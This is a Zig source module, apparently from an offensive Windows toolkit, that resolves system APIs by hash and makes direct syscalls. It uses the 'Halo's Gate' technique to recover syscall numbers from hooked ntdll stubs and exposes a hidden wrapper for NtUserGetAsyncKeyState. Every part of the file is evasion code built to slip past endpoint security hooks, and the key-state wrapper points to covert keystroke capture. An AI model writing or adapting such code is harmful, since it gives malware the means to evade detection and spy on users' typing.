const std = @import("std");
const root = @import("../root.zig");
const resolver = root.api.resolver;
const dbg = root.common.dbg;

pub inline fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

pub inline fn HalosGate(func_addr: [*]const u8) ?u16 {
    if (read_ssn(func_addr)) |ssn| return ssn;
    const distance: u16 = 32;
    var i: u16 = 1;
    while (i <= 500) : (i += 1) {
        if (read_ssn(func_addr + i * distance)) |ssn| return ssn - i;
        if (read_ssn(func_addr - i * distance)) |ssn| return ssn + i;
    }
    return null;
}

pub inline fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    var i: usize = 0;
    while (i < 50) : (i += 1) {
        if (func_addr[i] == 0x0F and func_addr[i + 1] == 0x05) return @intFromPtr(func_addr + i);
    }
    return null;
}

pub inline fn callSyscall(comptime dll_hash: u32, comptime func_hash: u32, args: anytype) usize {
    const addr = resolver.resolveAPI(dll_hash, func_hash) orelse return 0xC0000001;
    const ssn = HalosGate(@ptrCast(addr)) orelse return 0xC0000002;
    const gadget_addr = findSyscallGadget(@ptrCast(addr)) orelse return 0xC0000003;
    
    const ArgType = @TypeOf(args);
    var syscall_args: [12]usize = undefined;
    inline for (std.meta.fields(ArgType), 0..) |field, i| {
        const val = @field(args, field.name);
        syscall_args[i] = switch (@typeInfo(@TypeOf(val))) {
            .pointer, .optional => @intFromPtr(val),
            .int => @as(usize, @intCast(val)),
            .@"enum" => @as(usize, @intCast(@intFromEnum(val))),
            else => @compileError("Unsupported argument type"),
        };
    }

    const result = struct {
        fn do_syscall(s: u16, g: usize, a: [12]usize) usize {
            _ = g;
            const ssn_32: u32 = @as(u32, s);
            return asm volatile (
                \\mov %[ssn], %%eax
                \\mov %%rcx, %%r10
                \\syscall
                : [ret] "={rax}" (-> usize)
                : [ssn] "r" (ssn_32),
                  [arg1] "{rcx}" (a[0]),
                  [arg2] "{rdx}" (a[1]),
                  [arg3] "{r8}" (a[2]),
                  [arg4] "{r9}" (a[3])
                : .{ .rcx = true, .r11 = true, .r10 = true }
            );
        }
    }.do_syscall(ssn, gadget_addr, syscall_args);

    return result;
}

pub fn NtQuerySystemInformation(system_info_class: u32, system_info: ?*anyopaque, system_info_len: u32, return_len: ?*u32) usize {
    return callSyscall(resolver.H_NTDLL, comptime resolver.additiveHash("NtQuerySystemInformation"), .{ system_info_class, system_info, system_info_len, return_len });
}

pub fn NtUserGetAsyncKeyState(vKey: i32) usize {
    return callSyscall(resolver.H_WIN32U, comptime resolver.additiveHash("NtUserGetAsyncKeyState"), .{ vKey });
}
